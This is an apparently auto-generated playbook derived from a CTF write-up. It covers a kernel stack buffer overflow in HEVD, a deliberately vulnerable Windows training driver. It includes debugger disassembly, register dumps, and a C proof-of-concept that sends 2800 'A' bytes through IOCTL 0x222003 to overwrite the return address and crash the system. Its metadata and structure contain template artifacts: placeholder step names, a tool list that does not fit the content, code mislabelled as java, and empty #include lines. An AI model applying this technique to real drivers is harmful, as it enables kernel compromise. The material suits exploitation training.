# HEVD IOCTL BUFFER OVERFLOW STACK

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-979F4B5852BE2348`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/Kernel/HEVD/HEVD_IOCTL_BUFFER_OVERFLOW_STACK.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/Kernel/HEVD/HEVD_IOCTL_BUFFER_OVERFLOW_STACK.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF Collection
**Difficulty:** 

## Description

Public ctf collection write-up for HEVD IOCTL BUFFER OVERFLOW STACK.

## Concept

Public ctf collection write-up for HEVD IOCTL BUFFER OVERFLOW STACK.

## Objective

Reproduce the documented solution for HEVD IOCTL BUFFER OVERFLOW STACK and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```java
1: kd> u rip L40
HEVD!TriggerBufferOverflowStack [c:\projects\hevd\driver\hevd\bufferoverflowstack.c @ 70]:
fffff807`3d0965b4 48895c2408      mov     qword ptr [rsp+8],rbx
fffff807`3d0965b9 4889742410      mov     qword ptr [rsp+10h],rsi
fffff807`3d0965be 48897c2418      mov     qword ptr [rsp+18h],rdi
fffff807`3d0965c3 4154            push    r12
fffff807`3d0965c5 4156            push    r14
fffff807`3d0965c7 4157            push    r15
fffff807`3d0965c9 4881ec20080000  sub     rsp,820h
fffff807`3d0965d0 488bf2          mov     rsi,rdx
fffff807`3d0965d3 488bf9          mov     rdi,rcx
fffff807`3d0965d6 33db            xor     ebx,ebx
fffff807`3d0965d8 41bc00080000    mov     r12d,800h
fffff807`3d0965de 458bc4          mov     r8d,r12d
fffff807`3d0965e1 33d2            xor     edx,edx
fffff807`3d0965e3 488d4c2420      lea     rcx,[rsp+20h]
fffff807`3d0965e8 e813aff7ff      call    HEVD!memset (fffff807`3d011500)
fffff807`3d0965ed 90              nop
fffff807`3d0965ee 448d4301        lea     r8d,[rbx+1]
fffff807`3d0965f2 418bd4          mov     edx,r12d
fffff807`3d0965f5 488bcf          mov     rcx,rdi
fffff807`3d0965f8 ff154abaf7ff    call    qword ptr [HEVD!_imp_ProbeForRead (fffff807`3d012048)]
fffff807`3d0965fe 4c8bcf          mov     r9,rdi
fffff807`3d096601 4c8d0578290000  lea     r8,[HEVD! ?? ::NNGAKEGL::`string' (fffff807`3d098f80)]
fffff807`3d096608 448d7b03        lea     r15d,[rbx+3]
fffff807`3d09660c 418bd7          mov     edx,r15d
fffff807`3d09660f 448d734d        lea     r14d,[rbx+4Dh]
fffff807`3d096613 418bce          mov     ecx,r14d
fffff807`3d096616 ff15ecb9f7ff    call    qword ptr [HEVD!_imp_DbgPrintEx (fffff807`3d012008)]
fffff807`3d09661c 4c8bce          mov     r9,rsi
fffff807`3d09661f 4c8d057a290000  lea     r8,[HEVD! ?? ::NNGAKEGL::`string' (fffff807`3d098fa0)]
fffff807`3d096626 418bd7          mov     edx,r15d
fffff807`3d096629 418bce          mov     ecx,r14d
fffff807`3d09662c ff15d6b9f7ff    call    qword ptr [HEVD!_imp_DbgPrintEx (fffff807`3d012008)]
fffff807`3d096632 4c8d4c2420      lea     r9,[rsp+20h]
fffff807`3d096637 4c8d0582290000  lea     r8,[HEVD! ?? ::NNGAKEGL::`string' (fffff807`3d098fc0)]
fffff807`3d09663e 418bd7          mov     edx,r15d
fffff807`3d096641 418bce          mov     ecx,r14d
fffff807`3d096644 ff15beb9f7ff    call    qword ptr [HEVD!_imp_DbgPrintEx (fffff807`3d012008)]
fffff807`3d09664a 458bcc          mov     r9d,r12d
fffff807`3d09664d 4c8d058c290000  lea     r8,[HEVD! ?? ::NNGAKEGL::`string' (fffff807`3d098fe0)]
fffff807`3d096654 418bd7          mov     edx,r15d
fffff807`3d096657 418bce          mov     ecx,r14d
fffff807`3d09665a ff15a8b9f7ff    call    qword ptr [HEVD!_imp_DbgPrintEx (fffff807`3d012008)]
fffff807`3d096660 4c8d05892a0000  lea     r8,[HEVD! ?? ::NNGAKEGL::`string' (fffff807`3d0990f0)]
fffff807`3d096667 418bd7          mov     edx,r15d
fffff807`3d09666a 418bce          mov     ecx,r14d
fffff807`3d09666d ff1595b9f7ff    call    qword ptr [HEVD!_imp_DbgPrintEx (fffff807`3d012008)]
fffff807`3d096673 4c8bc6          mov     r8,rsi
fffff807`3d096676 488bd7          mov     rdx,rdi
fffff807`3d096679 488d4c2420      lea     rcx,[rsp+20h]
fffff807`3d09667e e83dabf7ff      call    HEVD!memcpy (fffff807`3d0111c0)
fffff807`3d096683 eb1b            jmp     HEVD!TriggerBufferOverflowStack+0xec (fffff807`3d0966a0)
fffff807`3d096685 8bd8            mov     ebx,eax
fffff807`3d096687 448bc8          mov     r9d,eax
fffff807`3d09668a 4c8d057f260000  lea     r8,[HEVD! ?? ::NNGAKEGL::`string' (fffff807`3d098d10)]
fffff807`3d096691 ba03000000      mov     edx,3
fffff807`3d096696 8d4a4a          lea     ecx,[rdx+4Ah]
fffff807`3d096699 ff1569b9f7ff    call    qword ptr [HEVD!_imp_DbgPrintEx (fffff807`3d012008)]
fffff807`3d09669f 90              nop
fffff807`3d0966a0 8bc3            mov     eax,ebx
fffff807`3d0966a2 4c8d9c2420080000 lea     r11,[rsp+820h]
fffff807`3d0966aa 498b5b20        mov     rbx,qword ptr [r11+20h]
fffff807`3d0966ae 498b7328        mov     rsi,qword ptr [r11+28h]
fffff807`3d0966b2 498b7b30        mov     rdi,qword ptr [r11+30h]
fffff807`3d0966b6 498be3          mov     rsp,r11
1: kd> bp fffff807`3d09667e
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** 1: kd> g
[+] UserBuffer: 0x000001F268370000
[+] UserBuffer Size: 0x200
[+] KernelBuffer: 0xFFFFF905982268F0
[+] KernelBuffer Size: 0x800
[+] Triggering Buffer Overflow in Stack
Breakpoint 2 hit
HEVD!TriggerBufferOverflowStack+0xca:
fffff807`3d09667e e83dabf7ff      call    HEVD!memcpy (fffff807`3d0111c0)
1: kd> r
rax=0000000000000000 rbx=0000000000000000 rcx=fffff905982268f0
rdx=000001f268370000 rsi=0000000000000200 rdi=000001f268370000
rip=fffff8073d09667e rsp=fffff905982268d0 rbp=ffffd0038a0170f0
 r8=0000000000000200  r9=0000000000000003 r10=0000000000000000
r11=0000000000000010 r12=0000000000000800 r13=ffffd0038547cbc0
r14=000000000000004d r15=0000000000000003
iopl=0         nv up ei ng nz na pe nc
cs=0010  ss=0018  ds=002b  es=002b  fs=0053  gs=002b             efl=00040282
HEVD!TriggerBufferOverflowStack+0xca:
fffff807`3d09667e e83dabf7ff      call    HEVD!memcpy (fffff807`3d0111c0)

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```java
#include 
#include 
 
 
int main()
{
    HANDLE hDriver = CreateFile("\\\\.\\HacksysExtremeVulnerableDriver", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (hDriver == INVALID_HANDLE_VALUE)
    {
        printf("[!] Error while creating a handle to the driver: %d\n", GetLastError());
        exit(1);
    }
 
    LPVOID uBuffer = VirtualAlloc(NULL, 2800, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    RtlFillMemory(uBuffer, 2800, 'A');
    DeviceIoControl(hDriver, 0x222003, (LPVOID)uBuffer, 2800, NULL, 0, NULL, NULL);
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** 1: kd> g
[+] UserBuffer: 0x00000200D6780000
[+] UserBuffer Size: 0xAF0
[+] KernelBuffer: 0xFFFFF90599C768F0
[+] KernelBuffer Size: 0x800
[+] Triggering Buffer Overflow in Stack
Breakpoint 2 hit
HEVD!TriggerBufferOverflowStack+0xca:
fffff807`3d09667e e83dabf7ff      call    HEVD!memcpy (fffff807`3d0111c0)
1: kd> r
rax=0000000000000000 rbx=0000000000000000 rcx=fffff90599c768f0
rdx=00000200d6780000 rsi=0000000000000af0 rdi=00000200d6780000
rip=fffff8073d09667e rsp=fffff90599c768d0 rbp=ffffd0038a017480
 r8=0000000000000af0  r9=0000000000000003 r10=0000000000000000
r11=0000000000000010 r12=0000000000000800 r13=ffffd0038547cbc0
r14=000000000000004d r15=0000000000000003
iopl=0         nv up ei ng nz na pe nc
cs=0010  ss=0018  ds=002b  es=002b  fs=0053  gs=002b             efl=00040282
HEVD!TriggerBufferOverflowStack+0xca:
fffff807`3d09667e e83dabf7ff      call    HEVD!memcpy (fffff807`3d0111c0)
1: kd> ? 0xaf0
Evaluate expression: 2800 = 00000000`00000af0

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```java
1: kd> pt
HEVD!TriggerBufferOverflowStack+0x10b:
fffff807`3d0966bf c3              ret
1: kd> dq rsp L10
fffff905`99c77108  41414141`41414141 41414141`41414141
fffff905`99c77118  41414141`41414141 41414141`41414141
fffff905`99c77128  41414141`41414141 41414141`41414141
fffff905`99c77138  41414141`41414141 41414141`41414141
fffff905`99c77148  41414141`41414141 41414141`41414141
fffff905`99c77158  41414141`41414141 41414141`41414141
fffff905`99c77168  41414141`41414141 41414141`41414141
fffff905`99c77178  41414141`41414141 41414141`41414141
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```java
1: kd> g
Access violation - code c0000005 (!!! second chance !!!)
HEVD!TriggerBufferOverflowStack+0x10b:
fffff807`3d0966bf c3              ret
```

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/Kernel/HEVD/HEVD_IOCTL_BUFFER_OVERFLOW_STACK.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/Kernel/HEVD/HEVD_IOCTL_BUFFER_OVERFLOW_STACK.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
